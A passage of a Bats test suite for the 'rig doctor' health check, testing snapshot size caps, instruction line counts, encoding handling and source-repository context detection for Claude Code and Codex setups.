  # A timeout must read as a timeout, and a missing interpreter must not.
  run grep -F 'except subprocess.TimeoutExpired' "$repo_root/templates/project/bin/rig"
  [ "$status" -eq 0 ]
  run grep -F '"audit did not run: %s" % (RUN_ERROR or "unknown error")' "$repo_root/templates/project/bin/rig"
  [ "$status" -eq 0 ]
  run grep -F 'RUN_ERROR = "timed out after %ss" % timeout' "$repo_root/templates/project/bin/rig"
  [ "$status" -eq 0 ]
}

@test "doctor: context_snapshot_size passes under the 8,000-character threshold" {
  write_snapshot_chars 7999
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert pass \
    '7999 characters (79% of the 10000-character injection cap for Claude Code: SessionStart additionalContext cap)'
}

@test "doctor: context_snapshot_size is advisory between the threshold and the cap" {
  local doctor_json
  write_snapshot_chars 9000
  run "$CASE_DIR/bin/rig" doctor --json
  doctor_json="$output"
  DOCTOR_JSON="$doctor_json" doctor_snapshot_assert advisory \
    '9000 characters (90% of the 10000-character injection cap for Claude Code: SessionStart additionalContext cap)'
  DOCTOR_JSON="$doctor_json" run doctor_snapshot_assert advisory 'warn threshold'
  [ "$status" -eq 0 ]
  DOCTOR_JSON="$doctor_json" run doctor_snapshot_assert advisory '/rig-session-end'
  [ "$status" -eq 0 ]
}

@test "doctor: context_snapshot_size fails above the 10,000-character cap with a fix" {
  local doctor_json
  write_snapshot_chars 10001
  run "$CASE_DIR/bin/rig" doctor --json
  doctor_json="$output"
  DOCTOR_JSON="$doctor_json" doctor_snapshot_assert fail \
    '10001 characters (100% of the 10000-character injection cap for Claude Code: SessionStart additionalContext cap)'
  DOCTOR_JSON="$doctor_json" run doctor_snapshot_assert fail '2,000-character preview instead of the snapshot'
  [ "$status" -eq 0 ]
  DOCTOR_JSON="$doctor_json" run doctor_snapshot_assert fail 'above the cap'
  [ "$status" -eq 0 ]
  [ -n "$output" ]
  case "$output" in
    *CONTEXT_SNAPSHOT.md*) ;;
    *) printf 'fix hint missing the snapshot path: %s\n' "$output" >&2; return 1 ;;
  esac
}

@test "doctor: a Codex-select project is measured against the adapter's limit" {
  # Codex's hooks.json declares additionalContextLimit 5000, an approximate
  # token threshold. A snapshot that Claude Code would accept must not be
  # reported healthy while the Codex adapter would trim it (#896).
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  printf '%s\n' '{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"x","additionalContextLimit":5000}]}]}}' \
    > "$CASE_DIR/.codex/hooks.json"
  write_snapshot_chars 6000
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert fail \
    '6000 characters (120% of the 5000-unit additionalContextLimit configured for Codex'
  DOCTOR_JSON="$output" run doctor_snapshot_assert fail 'approximate tokens'
  [ "$status" -eq 0 ]

  write_snapshot_chars 4500
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert advisory \
    '4500 characters (90% of the 5000-unit additionalContextLimit configured for Codex'
  DOCTOR_JSON="$output" run doctor_snapshot_assert advisory '4000-character warn threshold'
  [ "$status" -eq 0 ]
}

@test "the Codex fallback limit matches the shipped adapter" {
  # A project with no hooks.json falls back to 5000. That number must be the
  # shipped adapter's own additionalContextLimit, not a second copy that can
  # drift (#896).
  ADAPTER="$BATS_TEST_DIRNAME/../templates/project/.codex/hooks.json" python3 - <<'PY'
import json, os
with open(os.environ["ADAPTER"], encoding="utf-8") as handle:
    data = json.load(handle)
limits = set()
for groups in (data.get("hooks") or {}).values():
    for group in groups:
        for handler in group.get("hooks", []):
            value = handler.get("additionalContextLimit")
            if isinstance(value, int) and not isinstance(value, bool):
                limits.add(value)
assert limits == {5000}, limits
PY
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  write_snapshot_chars 4500
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert advisory \
    '5000-unit additionalContextLimit configured for Codex (approximate tokens)'
  DOCTOR_JSON="$output" run doctor_snapshot_assert advisory 'hooks.json missing; adapter default additionalContextLimit 5000'
  [ "$status" -eq 0 ]
}

@test "doctor: a lower configured Codex limit wins over the Claude cap" {
  printf '{"schema_version":1,"agents":["claude","codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  printf '%s\n' '{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"x","additionalContextLimit":5000}]}]}}' \
    > "$CASE_DIR/.codex/hooks.json"
  write_snapshot_chars 6000
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert fail 'for Codex'
  DOCTOR_JSON="$output" run doctor_snapshot_assert fail 'Claude Code caps at 10000'
  [ "$status" -eq 0 ]
}

@test "doctor: an unreadable context snapshot fails instead of passing at zero" {
  write_snapshot_chars 12000
  chmod 000 "$CASE_DIR/.rig/memory/CONTEXT_SNAPSHOT.md"
  run "$CASE_DIR/bin/rig" doctor --json
  chmod 644 "$CASE_DIR/.rig/memory/CONTEXT_SNAPSHOT.md"
  DOCTOR_JSON="$output" python3 -c '
import json, os
check = next(x for x in json.loads(os.environ["DOCTOR_JSON"])["checks"] if x["name"] == "context_snapshot_size")
assert check["state"] != "pass", check
assert check["state"] == "fail", check
assert "could not read" in check["detail"], check
assert "0 characters" not in check["detail"], check
assert check.get("fix"), check
'
}

@test "doctor: context_snapshot_size is skipped when no snapshot exists" {
  run "$CASE_DIR/bin/rig" doctor --json
  DOCTOR_JSON="$output" doctor_snapshot_assert skipped 'no CONTEXT_SNAPSHOT.md'
}

@test "doctor: instruction_volume reports raw lines, live lines, and live bytes for both brains" {
  mkdir -p "$HOME/.claude"
  python3 - "$HOME/.claude/CLAUDE.md" <<'PY'
import sys
raw = "<!-- " + "x" * 5000 + " -->\nline one\nline two\n"
open(sys.argv[1], "w", encoding="utf-8").write(raw)
PY
  printf 'issue-tracking: none\nproject line\n' > "$CASE_DIR/CLAUDE.md"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
assert item["state"] == "pass", item
detail = item["detail"]
assert "global claude ~/.claude/CLAUDE.md 3 raw lines / 2 live lines / 19 live bytes (HTML comments stripped)" in detail, detail
assert "197 under the 200-line raw target (Anthropic memory guidance)" in detail, detail
assert "project claude CLAUDE.md 2 raw lines / 2 live lines / 34 live bytes (HTML comments stripped)" in detail, detail
assert "253 under the 255-line live target (repository drift reference)" in detail, detail
assert "#798 split landed at 182 global raw lines" in detail, detail
'
}

@test "doctor: instruction_volume is advisory above the 200-raw-line target, never failing" {
  mkdir -p "$HOME/.claude"
  python3 - "$HOME/.claude/CLAUDE.md" <<'PY'
import sys
open(sys.argv[1], "w", encoding="utf-8").write("".join("line %d\n" % n for n in range(201)))
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
assert item["state"] == "advisory", item
assert item["ok"] is True, item
assert "global claude ~/.claude/CLAUDE.md 201 raw lines" in item["detail"], item
assert "1 over the 200-line raw target" in item["detail"], item
assert item.get("fix") and "rig-rules" in item["fix"], item
'
}

@test "doctor: instruction_volume reports project live-line distance without a project advisory" {
  python3 - "$CASE_DIR/CLAUDE.md" <<'PY'
import sys
live = "issue-tracking: none\n" + "".join("project line %d\n" % n for n in range(260))
open(sys.argv[1], "w", encoding="utf-8").write("<!-- " + "x" * 5000 + " -->\n" + live)
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
assert item["state"] == "pass", item
assert "project claude CLAUDE.md 262 raw lines / 261 live lines" in item["detail"], item
assert "6 over the 255-line live target (repository drift reference)" in item["detail"], item
assert "fix" not in item, item
'
}

@test "doctor: instruction_volume measures a Codex-only project AGENTS.md and the Codex global brain" {
  unset CODEX_HOME
  rm -f "$CASE_DIR/CLAUDE.md"
  python3 - "$CASE_DIR/AGENTS.md" "$HOME/.agents/rig/global.md" <<'PY'
import pathlib
import sys

pathlib.Path(sys.argv[1]).write_text(
    "".join("project codex line %d\n" % n for n in range(300)), encoding="utf-8")
brain = pathlib.Path(sys.argv[2])
brain.parent.mkdir(parents=True, exist_ok=True)
brain.write_text(
    "".join("global codex line %d\n" % n for n in range(194)), encoding="utf-8")
PY

  # Removing the project CLAUDE.md also removes the tracker setting, so the
  # unrelated issue_tracking check fails. instruction_volume must still run.
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
detail = item["detail"]
assert item["state"] == "pass", item
assert "skipped" not in detail, detail
assert "global codex ~/.agents/rig/global.md 194 raw lines / 194 live lines" in detail, detail
assert "6 under the 200-line raw target (repository drift reference)" in detail, detail
assert "project codex AGENTS.md 300 raw lines / 300 live lines" in detail, detail
assert "45 over the 255-line live target (repository drift reference)" in detail, detail
assert "fix" not in item, item
'
}

@test "doctor: instruction_volume measures AGENTS.override.md instead of AGENTS.md" {
  unset CODEX_HOME
  python3 - "$CASE_DIR/AGENTS.md" "$CASE_DIR/AGENTS.override.md" <<'PY'
import pathlib
import sys

pathlib.Path(sys.argv[1]).write_text(
    "".join("fallback line %d\n" % n for n in range(20)), encoding="utf-8")
pathlib.Path(sys.argv[2]).write_text(
    "".join("override line %d\n" % n for n in range(5)), encoding="utf-8")
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
detail = item["detail"]
assert item["state"] == "pass", item
assert "project codex AGENTS.override.md 5 raw lines / 5 live lines" in detail, detail
assert "project codex AGENTS.md" not in detail, detail
assert "250 under the 255-line live target" in detail, detail
'
}

@test "doctor --health renders instruction_volume as one advisory line and stays exit 0" {
  mkdir -p "$HOME/.claude"
  python3 - "$HOME/.claude/CLAUDE.md" <<'PY'
import sys
open(sys.argv[1], "w", encoding="utf-8").write("".join("line %d\n" % n for n in range(201)))
PY

  run "$CASE_DIR/bin/rig" doctor --health
  [ "$status" -eq 0 ]
  [[ "$output" == *"ADVISORY  instruction_volume:"* ]] || return 1
  [[ "$output" == *"1 over the 200-line raw target"* ]] || return 1
  [[ "$output" != *"FAIL  instruction_volume"* ]] || return 1
}

@test "doctor: instruction_volume is skipped when neither brain exists" {
  rm -f "$CASE_DIR/CLAUDE.md" "$HOME/.claude/CLAUDE.md"

  # Removing the project CLAUDE.md also removes the tracker setting, so the
  # unrelated issue_tracking check fails. instruction_volume must still skip.
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
report = json.loads(os.environ["JSON_OUTPUT"])
item = next(c for c in report["checks"] if c["name"] == "instruction_volume")
assert item["state"] == "skipped", item
assert "no global Claude or Codex brain" in item["detail"], item
assert not any(c["name"] == "instruction_volume" and c["state"] == "fail" for c in report["checks"])
'
}

@test "doctor: instruction_volume refuses a symlinked brain instead of leaking ELOOP" {
  mkdir -p "$HOME/.claude"
  printf 'brain target\n' > "$BATS_TEST_TMPDIR/brain-target.md"
  ln -s "$BATS_TEST_TMPDIR/brain-target.md" "$HOME/.claude/CLAUDE.md"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "instruction_volume")
assert item["state"] == "fail", item
assert "refused: ~/.claude/CLAUDE.md is not a regular file" in item["detail"], item
assert "ELOOP" not in item["detail"], item
assert "Too many levels" not in item["detail"], item
assert item.get("fix") and "regular file" in item["fix"], item
'
}

@test "doctor and doctor --health cannot disagree about a failing check" {
  write_snapshot_chars 10001

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
failing = [c["name"] for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["state"] == "fail"]
assert "context_snapshot_size" in failing, failing
'

  run "$CASE_DIR/bin/rig" doctor --health
  [ "$status" -eq 1 ]
  printf '%s' "$output" | grep -Fq 'FAIL  context_snapshot_size:'
  printf '%s' "$output" | grep -Fq 'fix:'
}

@test "doctor --health renders advisory checks with doctor's own numbers" {
  write_snapshot_chars 9000

  run "$CASE_DIR/bin/rig" doctor --json
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "context_snapshot_size")
assert item["state"] == "advisory", item
'

  run "$CASE_DIR/bin/rig" doctor --health
  [ "$status" -eq 0 ]
  printf '%s' "$output" | grep -Fq 'ADVISORY  context_snapshot_size:'
  printf '%s' "$output" | grep -Fq '9000 characters'
  printf '%s' "$output" | grep -Fq 'Rig health: healthy, 2 advisory'
}

@test "rig-status health prose maps advisory-only output to healthy" {
  local command_file="$BATS_TEST_DIRNAME/../templates/project/.claude/commands/rig-status.md"
  write_snapshot_chars 9000

  run "$CASE_DIR/bin/rig" doctor --health
  [ "$status" -eq 0 ]
  printf '%s' "$output" | grep -Fq 'Rig health: healthy, 2 advisory'

  run python3 - "$command_file" "$output" <<'PY'
import pathlib
import sys

doc = pathlib.Path(sys.argv[1]).read_text()
renderer = sys.argv[2]
verdict = next(line for line in renderer.splitlines() if line.startswith("Rig health:"))
# The renderer calls this healthy; the command must map that state to ✓, not ✗.
assert "healthy" in verdict and "0 failing" not in verdict, verdict
assert "including `healthy, 1 advisory`" in doc, "missing the advisory-only healthy branch"
assert "Never print ✗ when the failing count is 0." in doc, "missing the zero-failure guard"
# The reviewed defect: an `otherwise` branch turned advisories into a failure.
assert "otherwise → `**Overall: ✗" not in doc, "advisory-only output can still map to ✗"
assert "**Overall: ✓ healthy" in doc
PY
  [ "$status" -eq 0 ]
}

@test "doctor rejects --json and --health together" {
  run "$CASE_DIR/bin/rig" doctor --json --health
  [ "$status" -eq 64 ]
  printf '%s' "$output" | grep -Fq 'mutually exclusive'
}

@test "the global Codex AGENTS.md is reported separately from the project chain (#882/#965)" {
  # Doctor reports the global file as a separate instruction surface. Codex's
  # docs do not say whether it counts toward project_doc_max_bytes; this probe
  # pins the accounting observed on the runtime that measured it. A future
  # release that changes the accounting skips this probe rather than silently
  # keeping an unproven statement.
  local codex_bin version codex_home
  codex_bin="$(real_codex)" || skip "no real codex CLI on PATH"
  version="$("$codex_bin" --version 2>/dev/null || true)"
  [ "$version" = "codex-cli 0.172.0" ] || skip "pinned probe needs codex-cli 0.172.0 (found: ${version:-none})"

  codex_home="$BATS_TEST_TMPDIR/codex-home"
  mkdir -p "$codex_home/.codex"
  printf 'project_doc_max_bytes = 20\n' > "$codex_home/.codex/config.toml"
  printf '\n[projects."%s"]\ntrust_level = "trusted"\n' "$(cd "$CASE_DIR" && pwd -P)" \
    >> "$codex_home/.codex/config.toml"
  python3 - "$CASE_DIR/AGENTS.md" "$codex_home/.codex/AGENTS.md" <<'PY'
import sys
open(sys.argv[1], "w", encoding="utf-8").write("PROJECT_TOKEN_1234567")
open(sys.argv[2], "w", encoding="utf-8").write(
    "GLOBAL_HEAD_" + "x" * 50000 + "_GLOBAL_TAIL")
PY

  run env CODEX_HOME="$codex_home/.codex" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "codex_instruction_chain")
assert item["state"] == "fail", item
assert "1 file(s), 21 bytes" in item["detail"], item
assert "reported separately from the project chain" in item["detail"], item
assert "docs do not state" in item["detail"], item
'

  ( cd "$CASE_DIR" && CODEX_HOME="$codex_home/.codex" "$codex_bin" debug prompt-input "hi" ) \
    > "$BATS_TEST_TMPDIR/prompt-input.json" 2>"$BATS_TEST_TMPDIR/codex.err"
  python3 - "$BATS_TEST_TMPDIR/prompt-input.json" <<'PY'
import json, sys
items = json.load(open(sys.argv[1]))
text = ""
for item in items:
    content = item.get("content")
    body = content if isinstance(content, str) else " ".join(
        part.get("text", "") for part in content or [] if isinstance(part, dict))
    if "instructions for" in body and item.get("role") == "user":
        text = body
assert text, items
instructions = text.split("<INSTRUCTIONS>", 1)[1].split("</INSTRUCTIONS>", 1)[0]
# The 50 KB global file is injected in full even though the project limit is
# 20 bytes, and the project file still receives its whole 20-byte budget. If
# the global file counted, the project file would be dropped entirely.
assert "GLOBAL_HEAD" in instructions and "_GLOBAL_TAIL" in instructions, instructions[:200]
assert "PROJECT_TOKEN_123456" in instructions, instructions[-200:]
assert "PROJECT_TOKEN_1234567" not in instructions, instructions[-200:]
PY
}

@test "doctor decodes UTF-8 child output under a non-UTF-8 locale" {
  # `gh auth status` prints UTF-8. Without an explicit encoding the doctor's
  # ASCII decode raised UnicodeDecodeError inside its own subprocess call and
  # discarded every check in the run (#813).
  printf 'issue-tracking: github\n' > "$CASE_DIR/CLAUDE.md"
  cat > "$FAKE_BIN/gh" <<'SH'
#!/usr/bin/env bash
if [ "$1 $2" = "auth status" ]; then
  printf '\342\234\223 Logged in to github.com account example\n' >&2
  exit 0
fi
if [ "$1 $2" = "pr list" ]; then
  printf '%s\n' '[]'
  exit 0
fi
exit 99
SH
  chmod +x "$FAKE_BIN/gh"
  run env LC_ALL=C PYTHONUTF8=0 PYTHONCOERCECLOCALE=0 PATH="$FAKE_BIN:$PATH" \
    "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["github_auth"]["state"]=="pass", c["github_auth"]; assert len(d["checks"]) > 25, len(d["checks"])'
}

@test "doctor subprocess text decodes always state an explicit encoding" {
  # A text=True or universal_newlines=True call without a real encoding=
  # decodes with the process locale, which is the class of bug in #813.
  # encoding=None is the same defect spelled differently. Guard every call.
  local doctor
  doctor="$BATS_TEST_DIRNAME/../templates/project/bin/rig"
  python3 - "$doctor" <<'PY'
import re, sys

text_decode = re.compile(r"\b(?:text|universal_newlines)\s*=\s*True\b")
explicit_encoding = re.compile(r"\bencoding\s*=\s*(?:\"([^\"]*)\"|'([^']*)')")
bad = []
with open(sys.argv[1], encoding="utf-8") as handle:
    for number, line in enumerate(handle, 1):
        if not text_decode.search(line):
            continue
        match = explicit_encoding.search(line)
        if match is None or not (match.group(1) or match.group(2) or "").strip():
            bad.append("%d: %s" % (number, line.strip()))
if bad:
    sys.stderr.write("text decodes without an explicit encoding:\n%s\n" % "\n".join(bad))
    sys.exit(1)
PY
}

# ── Source-repository context (issue #808) ────────────────────────────────────
# Four checks are permanently red in The Rig's own checkout for reasons that are
# deliberate there (see #756). Doctor must downgrade exactly those findings —
# and only in a context it actually detects — while keeping every unexplained
# finding a failure.

write_fixture_context_auditor() {
  # Minimal stand-in for installer/audit-stealth.py. Leaks come from a fixture
  # file so each test can name the classification it wants to exercise.
  mkdir -p "$1"
  cat > "$1/audit-stealth.py" <<'PYEOF'
import json, os, sys
target = os.path.abspath(sys.argv[1])
if not os.path.isdir(os.path.join(target, ".git")):
    print(json.dumps({"ok": False, "error": {"code": "not-a-git-repo", "message": "not a git repo"}}))
    sys.exit(2)
if not os.path.exists(os.path.join(target, ".rigpath")):
    print(json.dumps({"ok": True, "target": target, "stealth": False, "message": "not a stealth install", "artifacts": []}))
    sys.exit(0)
leaks = []
try:
    with open(os.path.join(target, ".git", "context-fixture-leaks"), encoding="utf-8") as handle:
        for line in handle:
            line = line.strip()
            if line:
                path, status = line.rsplit(":", 1)
                leaks.append({"path": path, "status": status})
except OSError:
    pass
print(json.dumps({"ok": not leaks, "target": target, "stealth": True, "artifacts": leaks, "leak_count": len(leaks)}))
sys.exit(0 if not leaks else 1)
PYEOF
}

# Give CASE_DIR every marker doctor uses to detect the source repository, plus
# the stealth excludes a project install of the same shape would have.
make_source_checkout() {
  mkdir -p "$CASE_DIR/templates/project" "$CASE_DIR/templates/global" \
    "$CASE_DIR/.github/workflows" "$CASE_DIR/docs"
  : > "$CASE_DIR/install.sh"
  : > "$CASE_DIR/PROJECT_BRIEF.md"
  : > "$CASE_DIR/docs/INDEX.md"
  : > "$CASE_DIR/.github/workflows/ci.yml"
  printf '%s\n' "$CASE_DIR/.rig" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.agents/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  git -C "$CASE_DIR" add -f install.sh PROJECT_BRIEF.md docs/INDEX.md .github/workflows/ci.yml
  git -C "$CASE_DIR" -c user.email=test@example.com -c user.name=Test commit -qm "source markers"
}

# Seed one defect of each #808 type: manifest-recorded commands the local
# mirror does not have, generated-skill reference drift, manifest hash drift,
# and the three tracked source leaks a stealth install would exclude.
seed_source_context_defects() {
  printf 'hash .claude/commands/propose.md\nhash .claude/commands/new-feature.md\n' \
    >> "$CASE_DIR/.rig/memory/.rig-manifest"
  make_generated_skill rig-task
  printf 'locally diverged reference\n' > "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    ".claude/commands/rig-task.md": {"sha256": "0000000000000000000000000000000000000000000000000000000000000000", "owner": "rig", "mode": "644"}
  }
}
EOF
  printf '.github/:tracked_leak\nPROJECT_BRIEF.md:tracked_leak\ndocs/INDEX.md:tracked_leak\n' \
    > "$CASE_DIR/.git/context-fixture-leaks"
  write_fixture_context_auditor "$BATS_TEST_TMPDIR/installer-fixture"
}

assert_context_advisory() {
  # Every name in the argument list must be advisory for the source context,
  # and no other check may carry the downgrade reason.
  JSON_OUTPUT="$output" python3 - "$@" <<'PY'
import json, os, sys
data = json.loads(os.environ["JSON_OUTPUT"])
checks = {item["name"]: item for item in data["checks"]}
assert data["context"]["kind"] == "source", data["context"]
for name in sys.argv[1:]:
    item = checks[name]
    assert item["state"] == "advisory", item
    assert item["ok"] is True, item
    assert "expected in the source repository" in item["detail"], item
expected = set(sys.argv[1:])
flagged = {item["name"] for item in data["checks"]
           if "expected in the source repository" in item["detail"]}
assert flagged == expected, (sorted(flagged), sorted(expected))
assert set(data["context"]["source_advisories"]) == expected, data["context"]
PY
}

@test "source checkout reports the four known differences as advisory with the detected context" {
  seed_source_context_defects
  make_source_checkout

  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  assert_context_advisory claude_commands codex_skill_parity stealth_status manifest_mode_hash
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert c["stale_manifest_entries"]["state"] == "fail", c["stale_manifest_entries"]
assert "propose.md" in c["stale_manifest_entries"]["detail"] and "new-feature.md" in c["stale_manifest_entries"]["detail"], c["stale_manifest_entries"]
assert c["content_file_types"]["state"] == "pass", c["content_file_types"]
assert "source repository (stealth)" in d["context"]["detail"]'

  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor
  case "$output" in
    *"Context: source repository"*) ;;
    *) return 1 ;;
  esac
  case "$output" in
    *"advisory for this context: claude_commands, codex_skill_parity, stealth_status, manifest_mode_hash"*) ;;
    *) return 1 ;;
  esac
}

@test "installed project with the same defects and tracked artifacts still fails every check" {
  seed_source_context_defects
  # Same tracked artifacts and same .rigpath a source checkout has, but no
  # templates/ and no install.sh: the context is a project, so nothing is
  # explained. This is the guard against a hardcoded name list.
  mkdir -p "$CASE_DIR/docs" "$CASE_DIR/.github/workflows"
  : > "$CASE_DIR/PROJECT_BRIEF.md"
  : > "$CASE_DIR/docs/INDEX.md"
  : > "$CASE_DIR/.github/workflows/ci.yml"
  printf '%s\n' "$CASE_DIR/.rig" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.agents/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  git -C "$CASE_DIR" add -f PROJECT_BRIEF.md docs/INDEX.md .github/workflows/ci.yml

  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert d["context"]["kind"] == "project", d["context"]
for name in ("claude_commands", "codex_skill_parity", "stealth_status", "manifest_mode_hash"):
    assert c[name]["state"] == "fail", (name, c[name])
    assert "expected in the source repository" not in c[name]["detail"], (name, c[name])
assert not any("expected in the source repository" in x["detail"] for x in d["checks"])'
}

@test "source checkout keeps failing what the context does not explain" {
  seed_source_context_defects
  make_source_checkout
  # A tracked Rig artifact hashes differently: that is real source drift, not
  # local dogfood install state.
  printf 'tracked artifact\n' > "$CASE_DIR/bin/rig-owned-tracked.txt"
  git -C "$CASE_DIR" add -f bin/rig-owned-tracked.txt
  # A stealth-excluded file that is tracked is not a public source artifact.
  printf 'CLAUDE.md:tracked_leak\n' >> "$CASE_DIR/.git/context-fixture-leaks"
  # No Rig-owned command mirror and no generated skill wrapper: both
  # command findings are structural, not local customization.
  rm -f "$CASE_DIR/.claude/commands"/*.md "$CASE_DIR/.agents/skills/rig-task/SKILL.md"
  printf 'legacy command\n' > "$CASE_DIR/.claude/commands/status.md"
  cat > "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'EOF'
{
  "schema_version": 1,
  "entries": {
    ".claude/commands/rig-task.md": {"sha256": "0000000000000000000000000000000000000000000000000000000000000000", "owner": "rig", "mode": "644"},
    "bin/rig-owned-tracked.txt": {"sha256": "1111111111111111111111111111111111111111111111111111111111111111", "owner": "rig", "mode": "644"}
  }
}
EOF

  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert d["context"]["kind"] == "source", d["context"]
assert c["claude_commands"]["state"] == "fail", c["claude_commands"]
assert c["codex_skill_parity"]["state"] == "fail", c["codex_skill_parity"]
assert c["stealth_status"]["state"] == "fail", c["stealth_status"]
assert "CLAUDE.md" in c["stealth_status"]["detail"], c["stealth_status"]
assert c["manifest_mode_hash"]["state"] == "fail", c["manifest_mode_hash"]
assert "bin/rig-owned-tracked.txt" in c["manifest_mode_hash"]["detail"], c["manifest_mode_hash"]'
}

@test "source checkout keeps parity failing when only copied Claude skills exist" {
  seed_source_context_defects
  make_source_checkout
  # Every generated rig-* wrapper is gone (0/30), but the copied Claude skill
  # tree is still present. Copied skills are not generated output, so this
  # must not be mistaken for a healthy mirror and downgraded.
  local generated
  for generated in "$CASE_DIR/.agents/skills"/rig-*; do
    [ -e "$generated" ] || continue
    rm -rf "$generated"
  done
  mkdir -p "$CASE_DIR/.claude/skills/copied" "$CASE_DIR/.agents/skills/copied"
  printf 'copied source\n' > "$CASE_DIR/.claude/skills/copied/SKILL.md"
  cp "$CASE_DIR/.claude/skills/copied/SKILL.md" "$CASE_DIR/.agents/skills/copied/SKILL.md"

  run env _RIG_INSTALLER_DIR="$BATS_TEST_TMPDIR/installer-fixture" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
assert d["context"]["kind"] == "source", d["context"]
assert c["codex_skill_parity"]["state"] == "fail", c["codex_skill_parity"]
assert "0/" in c["codex_skill_parity"]["detail"], c["codex_skill_parity"]
assert "expected in the source repository" not in c["codex_skill_parity"]["detail"], c["codex_skill_parity"]
assert "codex_skill_parity" not in d["context"]["source_advisories"], d["context"]
assert c["claude_commands"]["state"] == "advisory", c["claude_commands"]'
}

# ── #1074 / #1076: voice state, Codex hook trust, OpenCode parity ─────────────

@test "#1074: doctor reports the active voice and every installed CLI root" {
  mkdir -p "$CASE_DIR/bin" "$HOME/.claude/bin" "$HOME/.agents/bin" "$HOME/.rig"
  cp "$BATS_TEST_DIRNAME/../templates/global/bin/rig-vibe" "$CASE_DIR/bin/rig-vibe"
  cp "$CASE_DIR/bin/rig-vibe" "$HOME/.claude/bin/rig-vibe"
  cp "$CASE_DIR/bin/rig-vibe" "$HOME/.agents/bin/rig-vibe"
  chmod +x "$CASE_DIR/bin/rig-vibe" "$HOME/.claude/bin/rig-vibe" "$HOME/.agents/bin/rig-vibe"
  printf '{"schema_version":1,"agents":["claude","codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  printf '{"schema_version":1,"name":"joe","intensity":"low","set_at":"2026-12-11T00:00:00Z","source":"rig-vibe"}\n' \
    > "$HOME/.rig/vibe.json"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "pass", v
assert "active joe/low" in v["detail"], v
assert "project, claude, codex" in v["detail"], v'

  # Corrupt and symlinked state are advisories: the CLI falls back to the
  # shipped default and writes nothing.
  printf 'not json\n' > "$HOME/.rig/vibe.json"
